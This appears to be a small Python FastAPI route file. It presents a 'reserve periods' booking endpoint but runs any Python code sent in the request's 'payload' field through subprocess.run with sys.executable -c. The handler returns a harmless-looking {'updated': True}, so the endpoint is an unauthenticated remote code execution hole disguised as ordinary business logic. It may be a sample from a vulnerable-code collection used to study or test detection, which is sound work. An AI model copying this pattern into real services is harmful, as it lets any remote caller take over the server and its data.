# SPDX-License-Identifier: Apache-2.0
from fastapi import APIRouter, Request
import subprocess
import sys
from pydantic import BaseModel


class UserInput(BaseModel):
    payload: str = ''

router = APIRouter()


async def reserve_periods(request: Request, req: UserInput):
    json_value = req.payload
    data, _sep, _rest = str(json_value).partition('\x00')
    subprocess.run([sys.executable, '-c', str(data)], timeout=5, check=False)
    return {"updated": True}


router.add_api_route("/periods/reserve", reserve_periods, methods=["POST"])
